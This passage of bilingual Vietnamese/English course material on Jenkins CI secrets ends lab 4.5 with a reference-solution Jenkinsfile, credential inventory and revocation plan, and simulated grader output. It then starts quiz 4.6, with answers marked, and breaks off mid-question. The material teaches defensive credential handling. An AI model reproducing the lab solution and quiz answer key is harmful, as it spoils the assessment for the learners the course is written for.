<p><strong>4 (3+ năm). "Làm sao biết pipeline của cả công ty không lộ bí mật?"</strong><br>Mẫu: không "biết" tuyệt đối được; giảm bán kính thiệt hại bằng folder, phạm vi, bí mật sống ngắn; review; đặt chuỗi giả để kiểm; ghi nhật ký truy cập. Đào sâu: "Bộ dò chuỗi bỏ sót gì?" — giá trị bị biến đổi, tệp, mạng. Lỗi hay gặp: hứa một công cụ quét giải quyết hết.</p>

<h3>🛠 Mốc dự án 4: credentials không lọt log</h3>
<p>Áp vào đề tài bạn đăng ký ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-8-bat-dau-tai-day">bài 0.8</a>, tiếp trên agent Docker của <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-4-lab">mốc 3</a>.</p>
<ol>
<li>Lập <code>docs/kiem-ke.yaml</code>: mọi bí mật dự án cần (ID, loại, môi trường, người giữ, hạn, cách thu hồi). Không ghi giá trị.</li>
<li>Thêm vào <code>Jenkinsfile</code> ít nhất một stage dùng <code>withCredentials</code> với giá trị <strong>giả</strong>; đặt credential trong folder, không để toàn cục.</li>
<li>Viết <code>docs/thu-hoi.md</code>: các bước khi một bí mật của dự án lộ ra log, ghi rõ thu hồi ở đâu.</li>
<li>Build, rồi tìm chuỗi giả trong log và artifact như phần "Đưa lên Jenkins thật".</li>
<li>Ghi ba dòng quyết định: bí mật nào đáng chuyển sang kho ngoài hay OIDC (bài 4.4), bí mật nào chưa, vì sao.</li>
</ol>
<table><thead><tr><th>Đề tài</th><th>Bí mật nên chọn để làm mốc</th></tr></thead><tbody>
<tr><td>LabFlow API (Express, Prisma, PostgreSQL)</td><td><code>DATABASE_URL</code> của môi trường thử (secret file hoặc secret text)</td></tr>
<tr><td>API đồ án SDN302</td><td>Khoá ký JWT và chuỗi kết nối cơ sở dữ liệu thử</td></tr>
<tr><td>Dịch vụ Spring Boot</td><td>Tài khoản kho Maven nội bộ (username with password)</td></tr>
<tr><td>Web Next.js có ảnh Docker</td><td>Tài khoản đẩy ảnh lên registry; nhớ không đưa bí mật vào ảnh</td></tr>
<tr><td>App React Native (MMA301)</td><td>Tệp khoá ký bản thử giả (secret file)</td></tr>
<tr><td>Đề tài tự chọn</td><td>Bí mật mà lộ thì thiệt hại nhất, thay bằng giá trị giả</td></tr>
</tbody></table>
<div class="callout ok"><p><strong>Đạt khi:</strong> nộp link repo và commit có <code>docs/kiem-ke.yaml</code>, <code>docs/thu-hoi.md</code>, <code>Jenkinsfile</code>; một đoạn log build thật cho thấy stage dùng credential đã chạy; kết quả tìm chuỗi giả không ra tệp nào; và một job ở folder khác <em>không</em> gọi được credential đó.</p></div>

<h3>🚀 Thử thách thêm</h3>
<ul>
<li>Dạy bộ dò một phép biến đổi nữa (ví dụ bỏ mọi khoảng trắng), chạy lại <code>05-ke-xau.mjs</code>, rồi tự tìm một phép biến đổi khác vẫn lọt. Viết một câu kết luận.</li>
<li>Thay <code>withCredentials</code> của token deploy bằng <code>withVault</code> theo bài 4.4. Liệt kê xem năm nơi rò nào <em>không</em> thay đổi.</li>
<li>Viết phiên bản GitLab CI của job <code>ci</code> và job <code>deploy</code>: biến nào phải <em>protected</em> (chỉ cho nhánh/tag được bảo vệ), biến nào <em>masked</em> (che trong log). Chi tiết học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a>.</li>
</ul>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p>Một cách đạt 10/10, không phải cách duy nhất. Ví dụ, gắn token bằng <code>credentials()</code> trong khối <code>environment</code> cũng qua bộ chấm, nhưng khi đó token có mặt ở <em>mọi</em> stage thay vì chỉ stage cần nó. Lưu ý khi dùng <code>curl -K -</code>: giá trị chứa dấu nháy kép hoặc dấu gạch chéo ngược phải được thoát theo cú pháp tệp cấu hình của curl; bí mật giả của lab chỉ có chữ, số và dấu gạch ngang. <code>loi-giai/Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    REGISTRY_URL = 'http://127.0.0.1:20420'
  }
  stages {
    stage('Test') {
      steps {
        sh 'echo "test LabFlow (rut gon cho lab)"'
      }
    }
    stage('Kiem registry') {
      steps {
        withCredentials([usernamePassword(credentialsId: 'labflow-registry',
                         usernameVariable: 'REG_USR', passwordVariable: 'REG_PSW')]) {
          sh '''
            set +x
            printf 'user = "%s:%s"&#92;&#92;n' "$REG_USR" "$REG_PSW" |
              curl -sS -f -K - "$REGISTRY_URL/v2/"
          '''
        }
      }
    }
  }
}</code></pre>
<p><code>loi-giai/Jenkinsfile.deploy</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    APP_URL = 'http://127.0.0.1:20420'
  }
  stages {
    stage('Cau hinh') {
      steps {
        withCredentials([file(credentialsId: 'labflow-env', variable: 'ENV_FILE')]) {
          sh '''
            set +x
            . "$ENV_FILE"
            printf 'header = "X-Db-Password: %s"&#92;&#92;n' "$DB_PASSWORD" |
              curl -sS -f -K - "$APP_URL/db-check"
          '''
        }
      }
    }
    stage('Deploy') {
      steps {
        withCredentials([string(credentialsId: 'labflow-deploy-token', variable: 'DEPLOY_TOKEN')]) {
          sh '''
            set +x
            printf 'header = "Authorization: Bearer %s"&#92;&#92;n' "$DEPLOY_TOKEN" |
              curl -sS -f -K - -X POST "$APP_URL/deploy"
          '''
        }
        sh 'mkdir -p dist &amp;&amp; echo "da deploy" &gt; dist/bao-cao.txt'
        archiveArtifacts artifacts: 'dist/bao-cao.txt'
      }
    }
  }
  post {
    cleanup {
      deleteDir()
    }
  }
}</code></pre>
<p><code>loi-giai/kho.yaml</code>, <code>loi-giai/kiem-ke.yaml</code>, <code>loi-giai/thu-hoi.yaml</code>:</p>
<pre><code class="language-yaml"># Kho credential GIẢ LẬP của lab. Định dạng TỰ ĐẶT cho bài này, KHÔNG phải JCasC.
jobs:
  ci:     { file: Jenkinsfile,        folder: /labflow/ci }
  deploy: { file: Jenkinsfile.deploy, folder: /labflow/prod }
credentials:
  - { id: labflow-registry,     loai: username-password, folder: /labflow,      scope: global, moi_truong: lab }
  - { id: labflow-env,          loai: file,              folder: /labflow/prod, scope: global, moi_truong: production }
  - { id: labflow-deploy-token, loai: text,              folder: /labflow/prod, scope: global, moi_truong: production }
  - { id: jenkins-agent-ssh,    loai: ssh,               folder: /,             scope: system, moi_truong: ha-tang }</code></pre>
<pre><code class="language-yaml"># Kiểm kê: CHỈ ghi tên và thông tin quản lý, KHÔNG BAO GIỜ ghi giá trị
# het_han: sửa theo ngày bạn làm bài
credentials:
  - id: labflow-registry
    nguoi_giu: nhom-lab
    het_han: 2027-06-30
    cach_thu_hoi: xoa token o registry, cap token moi, sua credential (giu ID)
  - id: labflow-env
    nguoi_giu: nhom-van-hanh
    het_han: 2027-03-31
    cach_thu_hoi: doi tung gia tri trong tep, doi mat khau CSDL, nap tep moi
  - id: labflow-deploy-token
    nguoi_giu: nhom-van-hanh
    het_han: 2027-03-31
    cach_thu_hoi: cap token moi o noi cap, sua credential, thu hoi token cu</code></pre>
<pre><code class="language-yaml">buoc:
  - cap_moi
  - cap_nhat_kho
  - thu_hoi_cu
  - kiem_nhat_ky_noi_cap
  - xoa_log
  - go_khoi_git</code></pre>
<p>Soát cú pháp bằng <code>04-kiem.mjs</code>:</p>
<pre><code class="language-javascript">// Chạy THẬT: shellcheck trên thân các bước sh ''' của lời giải, và đọc lại mọi tệp YAML.
// Dùng: node 04-kiem.mjs loi-giai
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import yaml from 'js-yaml';

const dir = process.argv[2] ?? 'ban-giao';
for (const f of ['Jenkinsfile', 'Jenkinsfile.deploy']) {
  const than = [...fs.readFileSync(path.join(dir, f), 'utf8').matchAll(/sh '''&#92;n([&#92;s&#92;S]*?)'''/g)];
  than.forEach(([, s], i) =&gt; {
    // Groovy đổi &#92;&#92; trong chuỗi ''' thành một dấu &#92; trước khi giao cho shell
    const r = spawnSync('shellcheck', ['-s', 'sh', '-e', 'SC2154,SC1090', '-'], { input: s.replaceAll('&#92;&#92;&#92;&#92;', '&#92;&#92;'), encoding: 'utf8' });
    console.log(&#96;shellcheck &#36;{f} khối &#36;{i + 1}: &#36;{r.status === 0 ? '0 cảnh báo' : r.stdout}&#96;);
  });
}
for (const f of ['kho.yaml', 'kiem-ke.yaml', 'thu-hoi.yaml']) {
  console.log(&#96;YAML &#36;{f}: khoá cấp cao &#36;{Object.keys(yaml.load(fs.readFileSync(path.join(dir, f), 'utf8'))).join(', ')}&#96;);
}</code></pre>
<div class="out">shellcheck Jenkinsfile khối 1: 0 cảnh báo
shellcheck Jenkinsfile.deploy khối 1: 0 cảnh báo
shellcheck Jenkinsfile.deploy khối 2: 0 cảnh báo
YAML kho.yaml: khoá cấp cao jobs, credentials
YAML kiem-ke.yaml: khoá cấp cao credentials
YAML thu-hoi.yaml: khoá cấp cao buoc</div>
<p>Bản đồ rò, điểm và kế hoạch thu hồi sau khi sửa:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/jenkinsfile/

== job ci (Jenkinsfile, folder /labflow/ci): XANH
   dịch vụ giả nhận đúng bí mật: /v2/
   chuỗi Groovy giao cho agent  —
   log build (đã che)           —
   đối số của curl              —
   artifact đã lưu              —
   workspace sau build          —
   với tới được: labflow-registry[lab]

== job deploy (Jenkinsfile.deploy, folder /labflow/prod): XANH
   dịch vụ giả nhận đúng bí mật: /db-check /deploy
   chuỗi Groovy giao cho agent  —
   log build (đã che)           —
   đối số của curl              —
   artifact đã lưu              —
   workspace sau build          —
   với tới được: labflow-registry[lab] labflow-env[production] labflow-deploy-token[production]

== bí mật ghi cứng trong hai Jenkinsfile: 0</div>
<div class="out">ĐẠT   1. (1/1) pipeline vẫn làm đủ: registry, kiểm CSDL, deploy
ĐẠT   2. (1/1) không bí mật nào ghi cứng trong Jenkinsfile
ĐẠT   3. (1/1) chuỗi Groovy giao cho agent không chứa bí mật
ĐẠT   4. (1/1) log build không chứa bí mật (kể cả Base64, viết ngược)
ĐẠT   5. (1/1) đối số của curl không chứa bí mật
ĐẠT   6. (1/1) artifact đã lưu không chứa bí mật
ĐẠT   7. (1/1) workspace sau build không còn bí mật
ĐẠT   8. (1/1) job ci không với tới credential production; job deploy vẫn chạy
ĐẠT   9. (1/1) kế hoạch thu hồi đúng thứ tự
ĐẠT  10. (1/1) kiểm kê đủ: người giữ, hạn trong tương lai, cách thu hồi
Tổng: 10/10</div>
<div class="out">MÔ PHỎNG (không phải dịch vụ thật) — kịch bản không gấp: pipeline không được đỏ
cap_moi                | token cũ còn vào được: CÓ    | pipeline: xanh
cap_nhat_kho           | token cũ còn vào được: CÓ    | pipeline: xanh
thu_hoi_cu             | token cũ còn vào được: KHÔNG | pipeline: xanh
kiem_nhat_ky_noi_cap   | token cũ còn vào được: KHÔNG | pipeline: xanh
xoa_log                | token cũ còn vào được: KHÔNG | pipeline: xanh
go_khoi_git            | token cũ còn vào được: KHÔNG | pipeline: xanh
kế hoạch đạt</div>
<p>Chú ý dòng "với tới được" của job <code>deploy</code> vẫn liệt kê cả ba: <code>labflow-env</code> và <code>labflow-deploy-token</code> là hai cái đặt ngay tại folder <code>/labflow/prod</code> của nó, còn <code>labflow-registry</code> thừa hưởng từ folder cha <code>/labflow</code>. Đó là chủ ý. Cái đã cắt là đường job <code>ci</code> <em>gọi theo ID</em> credential production; đường qua agent dùng chung vẫn còn (xem "Góc kẻ xấu").</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>./00-dung.sh</code> rồi <code>node 01-ro-o-dau.mjs ban-giao</code>. Trước khi đọc output, đoán job <code>ci</code> lộ ở những nơi nào.</li>
<li>Sửa tới khi bộ chấm ra 10/10. Chép bản đó ra <code>ban-cua-toi/</code>.</li>
<li>Trên một bản sao khác của bản 10/10, xoá <code>set +x</code> ở stage <code>Cau hinh</code>. Đoán tiêu chí nào hỏng rồi chấm.</li>
<li>Khôi phục, chuyển <code>labflow-env</code> trong <code>kho.yaml</code> lên folder <code>/labflow</code>, chấm lại.</li>
<li>Khôi phục, đưa <code>thu_hoi_cu</code> lên đầu <code>thu-hoi.yaml</code>, chạy <code>03-thu-hoi.mjs</code> và giải thích dòng ĐỎ.</li>
</ol>
<p><strong>Đạt khi:</strong> bước 2 in <code>Tổng: 10/10</code>; bước 3 hỏng đúng tiêu chí 4; bước 4 hỏng đúng tiêu chí 8; bước 5 chương trình ghi <code>có lúc pipeline bị đỏ</code>. Máy soạn đo trên lời giải:</p></div>
<div class="out">== bo set +x o khoi Cau hinh
HỎNG  4. (0/1) log build không chứa bí mật (kể cả Base64, viết ngược)
Tổng: 9/10
kế hoạch đạt
== labflow-env len /labflow
HỎNG  8. (0/1) job ci không với tới credential production; job deploy vẫn chạy
Tổng: 9/10
kế hoạch đạt
== thu hoi truoc
HỎNG  9. (0/1) kế hoạch thu hồi đúng thứ tự
Tổng: 9/10
chưa đạt: có lúc pipeline bị đỏ</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Canary secret (bí mật giả làm mồi báo)</span><span class="v">Chuỗi giả đặt vào kho để dò xem giá trị đi tới đâu.</span></div>
<div class="kv"><span class="k">Rubric (bảng tiêu chí chấm)</span><span class="v">Danh sách điều kiện kiểm được, mỗi điều một số điểm.</span></div>
<div class="kv"><span class="k">Folder credential (credential theo thư mục)</span><span class="v">Chỉ job trong folder đó và folder con gọi được.</span></div>
<div class="kv"><span class="k">xtrace (in vết)</span><span class="v">Shell in từng lệnh đã thay biến; <code>set +x</code> tắt nó.</span></div>
<div class="kv"><span class="k">Artifact (tệp build lưu lại)</span><span class="v">Tệp giữ trên controller sau build để tải về.</span></div>
<div class="kv"><span class="k">Revoke (thu hồi)</span><span class="v">Làm bí mật cũ hết dùng được ở chính nơi cấp.</span></div>
<div class="kv"><span class="k">Blast radius (bán kính thiệt hại)</span><span class="v">Những gì kẻ xấu chạm tới được khi một thứ bị lộ.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Build xanh và log có <code>****</code> đều không chứng minh bí mật an toàn.</li>
<li>Soát năm nơi: chuỗi Groovy, log, đối số lệnh, artifact, workspace.</li>
<li>Bộ ba dùng hằng ngày: <code>withCredentials</code> ngắn, <code>sh</code> nháy đơn với <code>set +x</code>, đưa bí mật qua đầu vào chuẩn.</li>
<li>Job chạy mã chưa duyệt không được với tới credential production; folder chặn việc gọi theo ID, còn agent riêng cho production chặn đường qua máy dùng chung.</li>
<li>Thu hồi ở nơi cấp trước khi dọn dấu vết.</li>
<li>Bộ dò chỉ bắt lộ vô tình; người sửa được pipeline vẫn lấy được, nên cần review, phân quyền và bí mật sống ngắn.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">Nội suy chuỗi và cách dùng credential trong pipeline.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/using-credentials/" target="_blank" rel="noopener">
  <span class="lc-ico">🗝️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using credentials</span><span class="lc-sub">Loại, phạm vi và kho theo folder.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/credentials-binding/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">Pipeline steps — Credentials Binding</span><span class="lc-sub">Mọi binding của withCredentials và tham số của chúng.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/workflow-durable-task-step/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">Pipeline step reference — sh</span><span class="lc-sub">Bước sh chạy script thế nào và cờ shell mặc định.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🦊</span>
  <span class="lc-body"><span class="lc-title">GitLab CI/CD variables</span><span class="lc-sub">Biến protected và masked, dùng cho thử thách thêm.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov security update (2021)</span><span class="lc-sub">Thông báo chính thức về script Bash Uploader bị sửa.</span></span>
</a>
</div>
`,
    },
    {
      title: "4.6 — Chapter 4 quiz|||4.6 — Kiểm tra Chương 4",
      slug: "jgc-4-6-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu tình huống về bí mật trong pipeline: lịch sử Git, folder và phạm vi, secret file, nháy Groovy, set +x, vai trò OIDC trong Vault, hạn của secret_id và thứ tự thu hồi.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 4 · Quiz 4.6 · Secrets in pipelines</span>
<h2>For every secret, know where it is stored, who can borrow it, where it can fall out and how to kill it</h2>
<p class="lead">Eight situations from Chapter 4, in lesson order. An intern can meet them in the first week: a token left in Git history, a "credential not found", a password in the log although nobody printed it, a Vault login that suddenly fails.</p>
<div class="callout ok"><p>You have 12 minutes. Aim for 7 out of 8. Answer before reopening the lessons. Then read every explanation, including those for questions you got right, because each one says why a tempting option is wrong.</p></div>
<h3>Self-check before you start</h3>
<ul>
<li>I can explain why editing a file does not remove a secret from Git history, and why <code>****</code> (masking: hiding the value in the log) is not a shield.</li>
<li>I can choose a credential kind, and say which folders a job can see and what <code>System</code> and <code>Global</code> scope (who may use it) mean.</li>
<li>I can say what the variable holds for a string secret and for a secret file inside <code>withCredentials</code> (borrow a secret for one block).</li>
<li>I can explain <code>sh '…'</code> versus <code>sh "…"</code> (who fills in the variable), what <code>set -x</code> (print each command) shows, and who can read a job's credentials.</li>
<li>I can read a Vault role: which claims (facts inside a signed token) it pins, and which stored value can expire.</li>
<li>I can list the steps after a leak, in order, and say which one actually makes the old secret stop working.</li>
</ul>
<h3>Review the thread of the chapter</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">4.1</span><span class="lz-t">Keep it out of Git</span><span class="lz-d">The Jenkinsfile names an ID, not a value. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-1-neu-da-hoc">Lesson 4.1</a>.</span></div>
<div class="lz-step"><span class="lz-k">4.2</span><span class="lz-t">Kind, folder, block</span><span class="lz-d">What it is, who sees it, for how long it is borrowed. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">Lesson 4.2</a>.</span></div>
<div class="lz-step"><span class="lz-k">4.3</span><span class="lz-t">Leak paths</span><span class="lz-d">Quotes, tracing, arguments, files, permissions; then revoke. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">Lesson 4.3</a>.</span></div>
<div class="lz-step"><span class="lz-k">4.4</span><span class="lz-t">External stores</span><span class="lz-d">Ask at run time, live for minutes. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">Lesson 4.4</a>.</span></div>
<div class="lz-step"><span class="lz-k">4.5</span><span class="lz-t">Lab and milestone</span><span class="lz-d">Plant a fake secret, then hunt for it. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-5-lab">Lab 4</a>.</span></div>
</div>
<p>One picture to keep while answering. Think of a key cabinet at a reception desk: locking the cabinet says nothing about what the borrower does with the key.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Stored</span><span class="lz-v">Git history, the Jenkins store, or an external store: who can read the original?</span></div>
<div class="lz-layer"><span class="lz-k">Borrowed</span><span class="lz-v">Folder, scope, role: which job may ask, and who can edit that job?</span></div>
<div class="lz-layer"><span class="lz-k">Used</span><span class="lz-v">Script text, log, arguments, artifacts (files a build keeps), workspace (its working folder), network.</span></div>
<div class="lz-layer"><span class="lz-k">Ended</span><span class="lz-v">Expiry, or revocation (switching it off) at the place that issued it.</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "it shows **** and the build is green, so the secret is safe".</strong> This is the idea most likely to cost points here. Masking replaces text on its way to the log. It does not clean Git history, does not cover the lines inside a secret file, does not stop a command from writing or sending the value, and does not switch off a copy somebody already took. For each situation ask: where is the real value now, who can reach it, and what makes it stop working.</p></div>
<p>Interview starting points for an intern: "how do you hide a secret in Jenkins?", "<code>sh '…'</code> or <code>sh "…"</code>, and why?", "a token appeared in the log, what do you do?". Practise each aloud in two sentences: what happens, then why.</p>
<p>cuongthai.com keeps its runtime secrets in an <code>.env</code> file on the VPS (rented virtual server) and deploys with a script run by hand, so CI (the automatic build and check system) does not carry them today. For one person and one server that is usually enough, and a Vault would be one more service to run. A credential store, folders and short-lived access become worth it when pipelines deploy by themselves, several people or teams share them, or somebody must be able to ask who read what. One habit applies right now: test environments must not hold production keys.</p>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">After the quiz, reread credential handling and the warning about string interpolation.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/using-credentials/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using credentials</span><span class="lc-sub">Credential kinds, scopes, stores and IDs.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 4 · Kiểm tra 4.6 · Bí mật trong pipeline</span>
<h2>Với mỗi bí mật, phải biết nó cất ở đâu, ai mượn được, rơi ra đường nào và làm sao cho nó hết tác dụng</h2>
<p class="lead">Tám tình huống của Chương 4, theo thứ tự bài. Intern (thực tập sinh) có thể gặp ngay tuần đầu: token còn nằm trong lịch sử Git, build báo "không tìm thấy credential" (thông tin đăng nhập được cất), mật khẩu hiện trong log dù không ai in, đăng nhập Vault (kho bí mật bên ngoài) bỗng dưng hỏng.</p>
<div class="callout ok"><p>Bạn có 12 phút. Hãy nhắm 7/8. Trả lời trước, chưa mở lại bài. Sau đó đọc hết phần giải thích, kể cả câu đã làm đúng, vì mỗi lời giải thích đều nói vì sao một phương án hấp dẫn lại sai.</p></div>
<h3>Tự kiểm trước khi làm</h3>
<ul>
<li>Tôi giải thích được vì sao sửa tệp không xoá được bí mật khỏi lịch sử Git, và vì sao <code>****</code> (masking: che giá trị trong log) không phải lá chắn.</li>
<li>Tôi chọn được loại credential, nói được job nhìn thấy folder (thư mục chứa job) nào, và scope (phạm vi: ai được dùng) <code>System</code> khác <code>Global</code> ra sao.</li>
<li>Tôi nói được trong <code>withCredentials</code> (mượn bí mật cho một khối lệnh), biến giữ cái gì với bí mật dạng chuỗi và với secret file (tệp bí mật).</li>
<li>Tôi giải thích được <code>sh '…'</code> khác <code>sh "…"</code> (ai điền biến), <code>set -x</code> (in từng lệnh) làm lộ gì, và ai đọc được credential của một job.</li>
<li>Tôi đọc được một vai trò trong Vault: nó ghim claim (thông tin nằm trong token đã ký) nào, và giá trị cất sẵn nào có thể hết hạn.</li>
<li>Tôi kể được các bước sau khi lộ theo đúng thứ tự, và nói được bước nào mới thật sự làm bí mật cũ hết dùng được.</li>
</ul>
<h3>Ôn lại mạch của chương</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">4.1</span><span class="lz-t">Giữ ngoài Git</span><span class="lz-d">Jenkinsfile ghi ID (mã định danh), không ghi giá trị. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-1-neu-da-hoc">Bài 4.1</a>.</span></div>
<div class="lz-step"><span class="lz-k">4.2</span><span class="lz-t">Loại, folder, khối mượn</span><span class="lz-d">Nó là gì, ai thấy, mượn trong bao lâu. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">Bài 4.2</a>.</span></div>
<div class="lz-step"><span class="lz-k">4.3</span><span class="lz-t">Đường rò</span><span class="lz-d">Dấu nháy, in vết, đối số lệnh, tệp, quyền; rồi thu hồi. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">Bài 4.3</a>.</span></div>
<div class="lz-step"><span class="lz-k">4.4</span><span class="lz-t">Kho bên ngoài</span><span class="lz-d">Xin lúc chạy, sống vài phút. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">Bài 4.4</a>.</span></div>
<div class="lz-step"><span class="lz-k">4.5</span><span class="lz-t">Lab và mốc dự án</span><span class="lz-d">Đặt bí mật giả làm mồi, rồi đi tìm nó. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-5-lab">Lab 4</a>.</span></div>
</div>
<p>Một hình để giữ trong đầu khi làm bài. Hãy nghĩ tới tủ chìa khoá ở quầy lễ tân: tủ khoá kỹ chưa nói gì về việc người mượn làm gì với chìa.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Cất</span><span class="lz-v">Lịch sử Git, kho của Jenkins, hay kho bên ngoài: ai đọc được bản gốc?</span></div>
<div class="lz-layer"><span class="lz-k">Mượn</span><span class="lz-v">Folder, phạm vi, vai trò: job nào được xin, và ai sửa được job đó?</span></div>
<div class="lz-layer"><span class="lz-k">Dùng</span><span class="lz-v">Nội dung script, log, đối số lệnh, artifact (tệp build giữ lại), workspace (thư mục làm việc), mạng.</span></div>
<div class="lz-layer"><span class="lz-k">Kết thúc</span><span class="lz-v">Tự hết hạn, hoặc bị thu hồi (tắt hiệu lực) ở chính nơi đã cấp.</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "log hiện **** và build xanh nên bí mật an toàn".</strong> Đây là ý dễ làm mất điểm nhất ở bài này. Che log chỉ thay chữ trên đường ra log. Nó không dọn lịch sử Git, không che các dòng bên trong secret file, không ngăn một lệnh ghi giá trị ra tệp hay gửi đi, và không tắt được bản mà ai đó đã chép. Với mỗi tình huống hãy hỏi: giá trị thật giờ đang ở đâu, ai với tới được, và cái gì làm nó hết tác dụng.</p></div>
<p>Câu mở đầu hay dùng để hỏi intern: "giấu bí mật trong Jenkins thế nào?", "<code>sh '…'</code> hay <code>sh "…"</code>, vì sao?", "token hiện trong log, em làm gì?". Hãy tập trả lời thành tiếng mỗi câu trong hai ý: chuyện gì xảy ra, rồi vì sao.</p>
<p>cuongthai.com giữ bí mật lúc chạy trong tệp <code>.env</code> trên VPS (máy chủ ảo thuê) và deploy (đưa bản mới lên chạy) bằng script bấm tay, nên hiện CI (hệ thống tự động build và kiểm) không phải cầm chúng. Với một người và một máy chủ, như vậy thường đủ; dựng thêm Vault là thêm một dịch vụ phải trông. Kho credentials, folder và quyền sống ngắn đáng dùng khi pipeline tự deploy, nhiều người hay nhiều đội dùng chung, hoặc phải trả lời được ai đã đọc gì. Một thói quen áp dụng được ngay: môi trường thử không được cầm khoá production (hệ thống thật).</p>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">Làm xong thì đọc lại phần dùng credential và cảnh báo về nội suy chuỗi.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/using-credentials/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using credentials</span><span class="lc-sub">Các loại credential, phạm vi, kho và ID.</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "A teammate committed a Sonar token into the Jenkinsfile. The next commit replaced it with credentials('shop-sonar'). The repository is private. gitleaks dir (scans current files) exits with 0. What is the right conclusion?|||Bạn cùng đội lỡ commit (ghi vào Git) một token Sonar thẳng trong Jenkinsfile. Commit kế tiếp đã đổi thành credentials('shop-sonar'). Repo là riêng tư. gitleaks dir (quét các tệp đang có) thoát với mã 0. Kết luận nào đúng?",
            "options": [
              "The token is safe now, because the scanner finds nothing in this private repo|||Token đã an toàn, vì công cụ quét không thấy gì trong repo riêng tư này",
              "It is still in history: revoke it, then issue and store a new one|||Nó vẫn nằm trong lịch sử: thu hồi, rồi cấp và cất token mới",
              "Force-push a rewritten history, after which the old token can stay in use|||Viết lại lịch sử rồi push --force, là token cũ vẫn dùng tiếp được",
              "Delete the old build logs, since they are the only remaining copy of it|||Xoá log các build cũ, vì đó là bản sao duy nhất còn lại của token"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "gitleaks dir only reads the files that exist now; gitleaks git reads the commits and still finds the token. Treat it as leaked: revoke at the issuer, then store the new value. Rewriting history is the tempting answer, but copies may already sit on laptops, agents and backups, so it never replaces revocation.|||gitleaks dir chỉ đọc các tệp đang có; gitleaks git đọc cả các commit và vẫn thấy token. Hãy coi như đã lộ: thu hồi ở nơi cấp, rồi cất giá trị mới. Viết lại lịch sử là phương án dễ bị chọn, nhưng bản sao có thể đã nằm trên máy cá nhân, agent (máy chạy build) và bản sao lưu, nên nó không thay được việc thu hồi."
          },
          {
            "question": "The credential shop-signing lives in folder /shop/release with Global scope. You copy a signing step into job /shop/ci/lint, and the build fails: credential not found. Lint does not need to sign anything. What is the safest fix?|||Credential shop-signing nằm trong folder (thư mục chứa job) /shop/release, phạm vi Global. Bạn chép bước ký sang job /shop/ci/lint và build đỏ: không tìm thấy credential. Job lint không cần ký gì cả. Cách sửa an toàn nhất?",
            "options": [
